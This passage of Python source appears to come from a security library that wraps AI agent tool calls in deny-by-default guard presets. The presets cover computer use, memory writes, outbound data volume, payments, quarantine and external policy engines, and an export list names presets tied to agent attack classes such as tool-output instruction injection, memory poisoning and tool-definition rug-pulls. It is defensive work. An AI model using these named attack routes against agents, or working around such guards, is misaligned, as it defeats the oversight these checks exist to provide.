    def _inspect(definition: Mapping[str, Any]) -> ToolDefinitionDecision:
        return guard.check(definition)

    return {
        "preset_id": "mcp_tool_definition_pin",
        "severity": "high",
        "default_action": "deny",
        "owasp": "ASI04",
        "approve": _approve,
        "check_tool": _check_tool,
        "inspect": _inspect,
        "check_listing": guard.validate_listing,
        "inspect_listing": guard.check_listing,
        "guard": guard,
        "drift_error": ToolDefinitionDriftError,
        "advisory_url": (
            "https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/"
        ),
    }


# Named preset constant for ergonomic opt-in.
MCP_TOOL_DEFINITION_PIN = mcp_tool_definition_pin_defaults()


# -----------------------------------------------------------------------------
# 0.17.0 call guards: computer use, memory writes, egress volume, AP2 payments
# -----------------------------------------------------------------------------


@preset(surface="call", attaches=True)
def computer_use_defaults(
    *,
    tools: Iterable[str] = ("computer", "computer.*", "computer_*"),
    region: tuple[float, float, float, float] | None = None,
    denied_actions: Iterable[str] = (),
    denied_keys: Iterable[str] | None = None,
    max_hold_seconds: float = 10.0,
) -> PresetBundle:
    """Check computer-use actions: unknown actions, typed secrets and shell commands, run-
    dialog and terminal shortcuts, coordinates outside a region (0.17.0).

    ``tools`` names the computer-use tools: Anthropic's ``computer`` tool and OpenAI's
    ``computer_call`` by default. Where each action is its own tool (Anthropic's computer
    toolset), list the names your host reports. See
    :mod:`agent_airlock.computer_use_guard`.
    """
    from .computer_use_guard import ComputerUseGuard

    options: dict[str, Any] = {
        "region": tuple(region) if region is not None else None,
        "denied_actions": frozenset(denied_actions),
        "max_hold_seconds": max_hold_seconds,
    }
    if denied_keys is not None:
        options["denied_keys"] = tuple(denied_keys)
    guard = ComputerUseGuard(**options)
    data = {
        "preset_id": "computer_use",
        "severity": "high",
        "default_action": "deny",
        "guard": guard,
    }
    binding = GuardBinding(guard=guard, id="computer_use", tools=tuple(tools))
    return PresetBundle(data, preset_id="computer_use", guards=(binding,))


@preset(surface="call", attaches=True)
def memory_write_defaults(
    *,
    tools: Iterable[str] = MEMORY_WRITE_TOOLS,
    max_bytes: int = 16_384,
    require_provenance: bool = False,
    trusted_provenance: Iterable[str] = (),
) -> PresetBundle:
    """Refuse memory writes that hide characters, carry injected directives, are too large,
    or (opt-in) have no host-recorded source (0.17.0). See
    :mod:`agent_airlock.memory_write_gate`."""
    from .memory_write_gate import MemoryWriteGate

    guard = MemoryWriteGate(
        tools=tuple(tools),
        max_bytes=max_bytes,
        require_provenance=require_provenance,
        trusted_provenance=frozenset(trusted_provenance),
    )
    data = {
        "preset_id": "memory_write",
        "severity": "high",
        "default_action": "deny",
        "guard": guard,
    }
    return PresetBundle(data, preset_id="memory_write", guards=_bind("memory_write", guard))


@preset(surface="call", attaches=True)
def egress_volume_defaults(
    *,
    max_bytes_per_call: int | None = 65_536,
    max_bytes_per_window: int | None = 1_048_576,
    max_calls_per_window: int | None = None,
    max_hosts_per_run: int | None = 20,
    window_seconds: float = 3600.0,
    exempt_hosts: Iterable[str] = (),
) -> PresetBundle:
    """Meter what a run sends to each destination host: bytes per call, bytes and calls per
    window, distinct destinations per run (0.17.0). See
    :mod:`agent_airlock.egress_volume_guard`."""
    from .egress_volume_guard import EgressVolumeGuard

    guard = EgressVolumeGuard(
        max_bytes_per_call=max_bytes_per_call,
        max_bytes_per_window=max_bytes_per_window,
        max_calls_per_window=max_calls_per_window,
        max_hosts_per_run=max_hosts_per_run,
        window_seconds=window_seconds,
        exempt_hosts=tuple(exempt_hosts),
    )
    data = {
        "preset_id": "egress_volume",
        "severity": "high",
        "default_action": "deny",
        "guard": guard,
    }
    return PresetBundle(data, preset_id="egress_volume", guards=_bind("egress_volume", guard))


@preset(surface="call", attaches=True)
def ap2_mandate_defaults(
    *,
    verifier: Any = None,
    tools: Iterable[str] = ("*pay*", "*checkout*", "*purchase*", "*transfer*"),
    mandate_arg: str = "payment_mandate",
    amount_arg: str = "amount",
    currency_arg: str = "currency",
    payee_arg: str = "payee_id",
    unchecked_constraints: Iterable[str] = (),
    store_path: str | None = None,
) -> PresetBundle:
    """Hold payment calls to the AP2 Payment Mandate they carry: verified by the host's
    ``verifier``, unexpired, a closed mandate used once and matched exactly, an open one's
    constraints and budget enforced (0.17.0). Without a ``verifier`` every payment is
    refused. See :mod:`agent_airlock.ap2_mandate_guard`."""
    from .ap2_mandate_guard import AP2MandateGuard

    guard = AP2MandateGuard(
        verifier=verifier,
        tools=tuple(tools),
        mandate_arg=mandate_arg,
        amount_arg=amount_arg,
        currency_arg=currency_arg,
        payee_arg=payee_arg,
        unchecked_constraints=frozenset(unchecked_constraints),
        store_path=store_path,
    )
    data = {
        "preset_id": "ap2_mandate",
        "severity": "critical",
        "default_action": "deny",
        "guard": guard,
    }
    return PresetBundle(data, preset_id="ap2_mandate", guards=_bind("ap2_mandate", guard))


@preset(surface="call", attaches=True)
def quarantine_defaults(*, store_path: str | None = None) -> PresetBundle:
    """Refuse every call from a quarantined agent or run, or to a quarantined tool (0.17.0,
    OWASP ASI10). ``store_path`` is a SQLite file ``airlock quarantine`` writes and every
    process reads; without one the store lives in this process. See
    :mod:`agent_airlock.quarantine`.

    Airlock creates the file owner-only (0600), so a process of another account cannot open
    one the operator's command created: the store raises and the guard is not built. Create
    a store several accounts share yourself, with the mode and group you want; Airlock keeps
    an existing file's mode."""
    from .quarantine import QuarantineGuard, QuarantineStore

    guard = QuarantineGuard(store=QuarantineStore(store_path))
    data = {
        "preset_id": "quarantine",
        "severity": "critical",
        "default_action": "deny",
        "guard": guard,
    }
    return PresetBundle(data, preset_id="quarantine", guards=_bind("quarantine", guard))


@preset(surface="call", attaches=True)
def cel_policy_defaults(*, expression: str, tools: Iterable[str] = ("*",)) -> PresetBundle:
    """Decide calls with a CEL expression over checked facts (0.17.0, ``[cel]`` extra).
    See :mod:`agent_airlock.policy_engines`."""
    from .policy_engines import CelEvaluator, ExternalPolicyGuard

    guard = ExternalPolicyGuard(CelEvaluator(expression), name="cel")
    data = {"preset_id": "cel_policy", "severity": "high", "default_action": "deny", "guard": guard}
    binding = GuardBinding(guard=guard, id="cel_policy", tools=tuple(tools))
    return PresetBundle(data, preset_id="cel_policy", guards=(binding,))


@preset(surface="call", attaches=True)
def cedar_policy_defaults(
    *,
    policies: str = "",
    policies_file: str | None = None,
    tools: Iterable[str] = ("*",),
) -> PresetBundle:
    """Decide calls with Cedar policies over checked facts (0.17.0, ``[cedar]`` extra): the
    principal is ``Agent::"<agent_id>"``, the action ``Action::"call"``, the resource
    ``Tool::"<tool>"``. See :mod:`agent_airlock.policy_engines`."""
    from .policy_engines import CedarEvaluator, ExternalPolicyGuard

    guard = ExternalPolicyGuard(
        CedarEvaluator(policies=policies, policies_file=policies_file), name="cedar"
    )
    data = {
        "preset_id": "cedar_policy",
        "severity": "high",
        "default_action": "deny",
        "guard": guard,
    }
    binding = GuardBinding(guard=guard, id="cedar_policy", tools=tuple(tools))
    return PresetBundle(data, preset_id="cedar_policy", guards=(binding,))


@preset(surface="call", attaches=True)
def opa_policy_defaults(
    *,
    url: str,
    path: str,
    timeout: float = 2.0,
    tools: Iterable[str] = ("*",),
) -> PresetBundle:
    """Decide calls with an OPA server's Rego policy over checked facts (0.17.0): POSTs
    ``{"input": facts}`` to ``<url>/v1/data/<path>``. See :mod:`agent_airlock.policy_engines`."""
    from .policy_engines import ExternalPolicyGuard, OpaEvaluator

    guard = ExternalPolicyGuard(OpaEvaluator(url=url, path=path, timeout=timeout), name="opa")
    data = {"preset_id": "opa_policy", "severity": "high", "default_action": "deny", "guard": guard}
    binding = GuardBinding(guard=guard, id="opa_policy", tools=tuple(tools))
    return PresetBundle(data, preset_id="opa_policy", guards=(binding,))


__all__ = [
    "PRESET_SURFACES",
    "PresetBuildError",
    "PresetBundle",
    "PresetNotAttachable",
    "PresetSurface",
    "attach_presets",
    "build_preset",
    "to_guards",
    # Factory functions (stateless; use these for dynamic overrides)
    "gtg_1002_defense_policy",
    "mex_gov_2026_policy",
    "owasp_mcp_top_10_2026_policy",
    "eu_ai_act_article_15_policy",
    "india_dpdp_2023_policy",
    "apply_india_dpdp_2023",
    "IndiaDPDP2023Bundle",
    "stdio_guard_ox_defaults",
    "oauth_audit_vercel_2026_defaults",
    "azure_mcp_cve_2026_32211_defaults",
    "AZURE_MCP_CVE_2026_32211_DEFAULTS",
    "ox_mcp_supply_chain_2026_04_defaults",
    "unit42_mcp_sampling_defaults",
    "UNIT42_MCP_SAMPLING_DEFAULTS",
    "openclaw_cve_2026_41349_defaults",
    "openclaw_cve_2026_41361_ipv6_ssrf_defaults",
    "codebase_mcp_cve_2026_5023_defaults",
    "CodebaseMcpInjectionBlocked",
    "flux159_mcp_kubernetes_cve_2026_39884_defaults",
    "mcpjam_cve_2026_23744_defaults",
    "claude_managed_agents_safe_defaults",
    "archived_mcp_server_advisory_defaults",
    "ArchivedMcpServerBlocked",
    "gitpilot_mcp_cve_2026_6980_defaults",
    "GitPilotRepoPathInjection",
    "windsurf_cve_2026_30615_defaults",
    "mcp_config_pin",
    "claude_code_security_review_cnc_2026_04",
    "gemini_cli_action_cnc_2026_04",
    "copilot_agent_cnc_2026_04",
    "mcp_atlassian_cve_2026_27825",
    "lan_unauth_mcp_guard",
    "agent_commerce_default_caps",
    "offensive_cyber_model_defaults",
    "mcpwn_cve_2026_33032_defaults",
    "mcpwn_cve_2026_33032_check",
    "is_destructive_tool",
    "UnauthenticatedDestructiveToolError",
    "flowise_cve_2025_59528_defaults",
    "flowise_cve_2025_59528_check",
    "FlowiseEvalTokenError",
    "high_value_action_deny_by_default",
    "HighValueActionBlocked",
    "mcp_stdio_meta_cve_2026_04",
    "mcp_elicitation_guard_2026_04",
    "mcp_config_path_traversal_cve_2026_31402",
    "managed_agents_outcomes_2026_05_06_defaults",
    "semantic_kernel_filter_eval_rce_2026_25592_26030_defaults",
    "readonly_sql_tool_args_2026_125322_defaults",
    "npm_oidc_publish_window_guard_defaults",
    "DEFAULT_MIN_RELEASE_AGE_HOURS",
    "mcp_stdio_command_injection_preset_defaults",
    "stdio_guard_eval_defaults_2026_05_15",
    "mcp_inspector_exposure_guard_defaults",
    "mcp_calc_server_bundle_defaults_2026_05_15",
    "code_sandbox_bridge_defaults",
    "openapi_doc_drift_guard_defaults",
    "metis_inspired_corpus_block_rate_regression_defaults_2026_05_18",
    "stainless_provenance_probe_defaults",
    "gemini_3_agent_defaults",
    "oauth_state_injection_guard",
    "gpt_5_5_spud_agent_defaults",
    "agent_capability_default_caps",
    "PresetMeta",
    "list_active",
    # Eagerly constructed defaults
    "GTG_1002_DEFENSE",
    "MEX_GOV_2026",
    "OWASP_MCP_TOP_10_2026",
    "EU_AI_ACT_ARTICLE_15",
    "INDIA_DPDP_2023",
    "STDIO_GUARD_OX_DEFAULTS",
    "OAUTH_AUDIT_VERCEL_2026_DEFAULTS",
    # V0.8.7 per-model-tier cost budget
    "STRICT_MODEL_TIER_BUDGET",
    "strict_tier_budget_policy",
    # V0.8.8 CVE-2026-35394 Mobile MCP intent guard
    "mobile_mcp_intent_guard_2026_05",
    "MOBILE_MCP_INTENT_GUARD_2026_05_DEFAULTS",
    "MobileMcpIntentBlocked",
    # V0.8.14 CVE-2026-21520 (Capsule ShareLeak / PipeLeak) indirect injection
    "capsule_indirect_injection_cve_2026_21520_defaults",
    "CAPSULE_INDIRECT_INJECTION_CVE_2026_21520_DEFAULTS",
    # V0.8.78 CVE-2026-75130 (Context7 "ContextCrush" instruction injection)
    "context7_contextcrush_cve_2026_75130_defaults",
    "CONTEXT7_CONTEXTCRUSH_CVE_2026_75130_DEFAULTS",
    "Context7InstructionInjectionError",
    # V0.8.16 CVE-2026-40933 (Flowise MCP-stdio adapter RCE)
    "flowise_mcp_stdio_guard_2026_defaults",
    "FlowiseMcpStdioInjectionError",
    # V0.8.18 DCIChecker (arXiv:2606.04769) description-vs-manifest guard
    "mcp_description_manifest_guard_defaults",
    # V0.8.19 CVE-2026-25874 (LeRobot pickle-over-unauthenticated-channel RCE)
    "lerobot_cve_2026_25874_defaults",
    "LEROBOT_CVE_2026_25874_DEFAULTS",
    # V0.8.20 CVE-2026-32625 (MCP server-URL env-interpolation secret leak)
    "mcp_server_env_interpolation_guard_defaults",
    # V0.8.21 CVE-2026-11393 (codegen triple-quote / delimiter break-out RCE)
    "codegen_delimiter_injection_guard_defaults",
    # V0.8.27 CVE-2026-44211 (Cline cross-origin WebSocket hijack; CWE-1385/CWE-306)
    "cline_cve_2026_44211_defaults",
    # V0.8.29 CVE-2026-47390 (SSRF-protection bypass via alt-encoding / rebinding; CWE-918)
    "ssrf_egress_guard_defaults",
    "token_audience_defaults",
    # V0.10.28 shell syntax and package specs in string tool arguments (nine CVEs, 27-28 Oct)
    "tool_arg_sink_defaults",
    "TOOL_ARG_SINK_CVES",
    "TOOL_ARG_SINK_OPTION_ARGS",
    # Callable names in dispatch arguments (CVE-2026-119050, Agno PandasTools)
    "reflection_sink_defaults",
    # V0.10.29 secrets and personal data in memory-write arguments (mem0ai/mem0#7283)
    "argument_secret_defaults",
    "MEMORY_WRITE_TOOLS",
    # V0.8.34 GHSA-mrvx-jmjw-vggc (SafeURL DNS-rebinding: resolve + re-validate at call time)
    "dns_rebinding_safe_url_defaults",
    # V0.8.30 CVE-2026-11624 (MCP HTTP-transport Origin/Host DNS-rebinding; CWE-346)
    "mcp_origin_host_guard_defaults",
    # V0.8.31 CVE-2026-53820 (OpenClaw exec-denylist bypass at MCP loopback session-spawn; CWE-693)
    "openclaw_cve_2026_53820_defaults",
    # V0.8.41 MCP 2026-07-28 final-spec hardening (SEP-2468 iss + server-card trust boundary)
    "mcp_spec_2026_07_defaults",
    "MCP_SPEC_2026_07",
    "mcp_stateless_conformance_2026_07_defaults",
    "MCP_STATELESS_CONFORMANCE_2026_07",
    "mcp_spec_2026_07_header_integrity_defaults",
    "MCP_SPEC_2026_07_HEADER_INTEGRITY",
    # V0.8.69 MCP 2026-07-28 stateless handle channel (deny-by-default). Shipped registered
    # and re-exported from the package root but missing from this list until v0.8.71; the
    # three-set parity test in tests/presets/test_registry_parity.py now makes that fail.
    "mcp_spec_2026_07_28_handle_trust_defaults",
    "MCP_SPEC_2026_07_28_HANDLE_TRUST",
    # V0.8.33 Agentjacking / CVE-2026-42824 (untrusted tool-OUTPUT instruction injection)
    "untrusted_tool_output_defaults",
    "UNTRUSTED_TOOL_OUTPUT",
    # V0.8.22 CVE-2026-42271 (LiteLLM MCP-bridge subprocess command/args/env RCE; CISA KEV)
    "mcp_subprocess_arg_injection_guard_defaults",
    # V0.8.25 Goal-Autopilot (arXiv:2606.11688) fail-closed terminal-claim guard
    "no_false_success_defaults",
    # MCP 2026-07-28 spec-guard presets — shipped and registered via @preset, but
    # previously omitted from __all__ (the old name-suffix list_active heuristic
    # picked them up anyway, masking the gap). Exported here so the public surface
    # matches list_active().
    "mcp_schema_2020_12_contract_defaults",
    "mcp_meta_trust_2026_07_defaults",
    "mcp_step_up_scope_2026_07_defaults",
    "mcp_tasks_lifecycle_2026_07_defaults",
    "mcp_tasks_2026_07_28_defaults",
    "mcp_elicitation_provenance_2026_07_defaults",
    "mcp_attested_admission_defaults",
    # V0.8.84 ASI04 rug-pull: pin a tool definition on approval, deny on drift.
    "mcp_tool_definition_pin_defaults",
    "shell_command_defaults",
    "MCP_TOOL_DEFINITION_PIN",
    "computer_use_defaults",
    "memory_write_defaults",
    "egress_volume_defaults",
    "ap2_mandate_defaults",
    "quarantine_defaults",
    "cel_policy_defaults",
    "cedar_policy_defaults",
    "opa_policy_defaults",
]
